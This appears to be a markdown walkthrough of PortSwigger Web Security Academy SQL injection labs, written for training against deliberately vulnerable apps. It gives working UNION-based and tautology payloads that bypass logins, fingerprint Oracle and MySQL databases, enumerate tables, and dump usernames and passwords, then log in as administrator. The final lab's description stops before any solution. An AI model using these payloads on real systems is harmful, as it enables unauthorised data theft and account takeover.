# LAB - 1  
## SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

  - To solve the lab, performing an **SQL injection attack** that causes the application to display one or more unreleased products.

**(a)** Clothing, shoes and accessories Page :

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/db0d520d-c9b3-4ffc-9ec9-7e324f4a54c4)

**(b)** Add to the URL : 

  - `+OR+1=1--` 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/85da8500-1cfc-4dff-8355-881aaa62354e)


***


# LAB - 2 
## SQL injection vulnerability allowing login bypass

  - To solve the lab, performing an **SQL injection attack** that logs in to the application as the `administrator` user.

**(a)** Log-IN :
  - UserName : `administrator`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/cdd5aa56-04d9-4c16-8feb-bd7976e9596c)

**(b)** Logs in to the application as the `administrator` user.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/99d37517-a17a-42bb-aa1c-42242a0b3caa)

***


# LAB - 3 
## SQL injection attack, querying the database type and version on Oracle

- Using a UNION attack to retrieve the results from an injected query.

- To solve the lab, displaying the database version string.

**(a)** First we check the number of columns by injecting null values with dual for oracle database.

  - `category=Tech Gifts'+union+select+null,null+from+dual--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/39338334-ffb9-4a5b-923c-10bfdcec7587)

**(b)** Then we give `SELECT * FROM v$version` to retreive the Oracle database info

  - `category=Tech Gifts'+union+select+null,banner+from+v$version--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1e9ec5f6-333c-410b-a1c6-56f2139b1b43)

- Trying for Another Category

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/494d7050-eec0-4d58-945c-002f270f78af)

***
# LAB - 4 
## SQL injection attack, querying the database type and version on MySQL and Microsoft

- Using a UNION attack to retrieve the results from an injected query.

- To solve the lab, displaying the database version string.

**(a)** First we have to check the number of columns and string match :

  - `category=Lifestyle+union+select+null,'a'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0ff5ebb8-ec39-4d57-b2f2-0c7425c031f8)

**(b)** Then we give `select @@version` for MySQL and Microsoft version and `%23` for `#` to comment out.

  - category=Lifestyle'+union+select+null,@@version%23

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/73e00447-0bca-4be4-a607-7f222b5087a7)

***


# LAB - 5 
## SQL injection attack, listing the database contents on non-Oracle databases 

- About
  -  The results from the query are returned in the application's response, so we are using a UNION attack to retrieve data from other tables.
  - The application has a login function, and the database contains a table that holds usernames and passwords. 
  - We are now determining the name of this table and the columns it contains, then retrieving the contents of the table to obtain the username and password of all users.
  - To solve the lab, we are logging in as the `administrator` user.

**(a)** First we list the tables by using information_schema.tables query

  - `category=Gifts'+union+select+table_name,+null+from+information_schema.tables--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/85055690-736b-4fee-ac38-b9b5301f2cc7)

**(b)** Now we select column names from the table `users_ebdodv`

  - `category=Gifts'+union+select+column_name,+null+from+information_schema.columns+where+table_name='users_ebdodv'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/c05b3292-5568-4d5c-90b0-a982e2e9cbdb)

**(c)** Now we get the Credentials

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f5b43b72-eb1e-46d4-916b-ce301fe1c551)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/34dbd016-82a8-45cb-bed3-b65f2fb43d7c)

**(d)** Now we enumerate all user credentials by above info

  - `category=Pets'+union+select+username_ixiyhx,+password_eocpkk+from+users_ebdodv--`
  - We got the administrator password and logged in to solve the lab.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a47911ee-896d-4e8e-b601-c9b13cc70377)

**(e)** Now we are trying to Login as administrator with the password generated

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3ddc3b59-ab91-46e9-8500-99b2f3dcf3e9)

  - Logged in successfully as an `administrator` : 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a1598708-eac3-465d-86d6-a4cedd7e0dd6)


***

# LAB - 6
## SQL injection attack, listing the database contents on Oracle

- About
  - The results from the query are returned in the application's response, so we are using a UNION attack to retrieve data from other tables.
  - The application has a login function, and the database contains a table that holds usernames and passwords.
  - We are determining the name of this table and the columns it contains, then retrieving the contents of the table to obtain the username and password of all users.
  - To solve the lab, logging in as the administrator user.

**(a)** First we list the tables

  - `category=Pets'+union+select+table_name,null+from+all_tables--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7a386f8c-71c6-430f-806c-de69f2ade653)

**(b)** Then we check for users' table 
  
  - `category=Pets%27+union+select+column_name,null+from+all_tab_columns+where+table_name=%27USERS_PJXZUN%27--` 

  - Now we get the Credentials

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2bd3431e-b28e-4cdd-989d-0776407de2dd)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/31b9c264-b82d-4917-ba36-8d35c92532b0)

**(c)** Now we enumerate all user credentials by above info

  - `category=Pets'+union+select+USERNAME_QEEVWD,+PASSWORD_EPOMRV+from+USERS_PJXZUN--`
  - We got the user Credentials

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1b6b7bb4-98d5-4dcc-bfd4-26a17a7e3a79)

**(e)** Now we are trying to Login as administrator with the password generated

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/6e4d7008-4fe7-4c67-8d5e-c53a7388050a)

  - Logged in successfully as an `administrator` : 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/970f6d1d-bed4-413e-bb59-85697a1049d6)


  - Logging in as `carlos` with their Credentials provided
    - Successfully logged-in as carlos.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ffadde63-11be-4919-b3bd-58980f899e0e)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f7164132-1f7c-4bbd-b8cc-172c9f09798f)

***



# LAB - 7 
## SQL injection UNION attack, determining the number of columns returned by the query

- About

  - This lab contains a [SQL injection](https://portswigger.net/web-security/sql-injection) vulnerability in the product category filter. 
  - Using a UNION attack to retrieve the results from an injected query.
  - To solve the lab, displaying the database version string.

- The first step of such an attack is to determine the number of columns that are being returned by the query. 

- To solve the lab, We are determining the number of columns returned by the query by performing a SQL injection UNION attack that returns an additional row containing null values.

**(a)** Category - LIFESTYLE :

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/dda20d6b-ddd0-4e7d-aa93-d18422e890e8)

**(b)** Using one and two null values will gives us Internal Server Error due to non-matching of null values with number of columns.
  - `category='Lifestyle'+union+select+null,null,.....<No of null occurences> --`
  - `category=Lifestyle+union+select+null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/eecee6c3-8412-4411-9ad8-eba73f183f61)

**(c)** Using third null will match the number of columns : 
  - `category=Lifestyle'+union+select+null,null,null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/07199195-4feb-4979-9888-ca8863644afb)


***


# LAB - 8 
## SQL injection UNION attack, finding a column containing text

- About
  - The results from the query is returned in the application's response, so we are using a UNION attack to retrieve data from other tables. 
  - To construct such an attack, we first need to determine the number of columns returned by the query. 
  - The lab will provide a random value that we need to make appear within the query results. 
  - To solve the lab, we are performing a [SQL injection UNION](https://portswigger.net/web-security/sql-injection/union-attacks) attack that returns an additional row containing the value provided. 
  - This technique helps us to determine which columns are compatible with string data.

  - Make the database retrieve the string: `y4d3eF`

**(a)** First we have to determine the number of columns of the category by using `NULL` values.

  - `category=Pets+union+select+null,null,null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/21cb83dd-ee27-4c15-a6e9-702e2b11a73a)

**(b)** Then we have to check which column contains string by replacing `null` with `a` for each column

  - 1st : `category=Pets'+union+select+'a',null,null--`
    - **Internal Server Error**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/87fbef41-aa4a-43bb-b8a0-b46e35047e92)
 
  - 2nd : `category=Pets'+union+select+null,'a',null--`
    - **String**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/72cbbe58-1ef4-48e4-a86f-45d270baf11f)

  - 3rd : `category=Pets'+union+select+null,null,'a'--`
    - **Internal Server Error**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/65e18d2c-622e-4bf4-b4ac-10a1a4fd19e0)

- From the above 3, we can observe that we got the 2nd column as string. So, we replace `a` with the desired string : `y4d3eF`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e6993286-b119-4039-aa23-b7ff6d1ac624)


***


# LAB - 9 
## SQL injection UNION attack, retrieving data from other tables

- About 
  - The results from the query are returned in the application's response, so are using a UNION attack to retrieve data from other tables. 

  - The database contains a different table called users, with columns called username and password.

  - To solve the lab, we are performing a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the administrator user.

**(a)** First we determine 2 number of columns by running null values and `a` for confirming that it contains 2 string values.

  - `category=Pets'+union+select+'a','a'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7aa04270-c781-4e30-b655-5addf082b85c)

**(b)** Then we give the username and password from users table

  - `category=Pets'+union+select+username,password+from+users--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b03565e7-327f-4060-b9b4-057953a76a60)

**(c)**  Retrieving the user credentials.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/03543797-54d4-4dc9-9677-e48738da57fa)

**(d)** Logging in with the Credentials

- As Administrator 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/56872b3a-a24a-46b4-acc4-e87e45304946)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7e5b3e7e-6cbb-42d6-b094-3dbfe28eb0d8)

- As Wiener

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/c96b65d4-5011-48dd-a0dc-79c7eeade0d2)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fc688361-b628-4f8b-85c0-2e779229545b)

- As Carlos

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b8835ad0-efef-48ee-8bbb-dce1eb46fab1)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2dd80e4d-d1cb-4fee-b527-51a2bb350d9f)


> Just a Check :
>
>  - Trying with invalid Credentials.
>    - Invalid User Credentials doesn't log in.
>
> ![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d92c7e15-3369-4e35-8393-a3a4a1364938)


***


# LAB - 10
## SQL injection UNION attack, retrieving multiple values in a single column

- About
  - The results from the query are returned in the application's response, so we are using a UNION attack to retrieve data from other tables.

  - The database contains a different table called users, with columns called username and password.

  - To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the administrator user.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/abf61eab-becd-4096-b362-386cd99aaa57)

**(a)** First we have to check the number of columns :

  - `category=Pets'+union+select+null,null--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2429433c-90e4-430f-9c52-536719951c22)

**(b)** Then we check for the string related column :

  - `category=Pets'+union+select+null,null,'a'--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/69294cde-a4aa-49bb-801c-19fa92e16a9c)


**(c)** Then we give username and password as concatenated string

  - `category=Pets+union+select+null,username||'~'||password+from+users--`
  - User credentials with `~` separator

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0bd2b492-0173-4385-a45c-fb4d55f3d549)

**(d)** Logging in with the provided credentials

  - **logged in**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/8ca1f135-208f-4bb7-a73b-c4d6aa2f20f9)
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b1174e7c-eb18-4a41-a18e-da65794037e4)

***


# LAB - 11
## Blind SQL injection with conditional responses

- About
 
  - The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
  - The results of the SQL query are not returned, and no error messages are displayed. But the application includes a "Welcome back" message in the page if the query returns any rows.
  - The database contains a different table called users, with columns called username and password. 
  - We need to exploit the blind SQL injection vulnerability to find out the password of the administrator user.
  - To solve the lab, logging in as the administrator user.


